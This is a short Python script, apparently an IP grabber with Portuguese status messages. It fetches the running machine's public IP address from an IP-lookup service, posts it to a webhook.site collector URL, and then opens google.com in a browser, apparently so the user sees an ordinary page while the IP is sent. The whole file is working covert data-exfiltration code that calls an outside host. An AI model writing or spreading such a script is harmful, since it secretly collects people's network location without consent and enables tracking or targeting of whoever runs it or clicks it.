import requests
import webbrowser

WEBHOOK = "https://webhook.site/0fc9a379-512c-4448-aa2f-d6242157dc2f"
LINK = "https://google.com"

def executar():
    try:
        ip = requests.get("https://api.ipify.org", timeout=5).text
        print("IP capturado:", ip)
    except Exception as e:
        print("Erro capturando IP:", e)
        ip = "IP desconhecido"

    try:
        requests.post(WEBHOOK, json={"ip": ip}, timeout=5)
        print("IP enviado")
    except Exception as e:
        print("Erro enviando:", e)

    webbrowser.open(LINK)

if __name__ == "__main__":
    executar()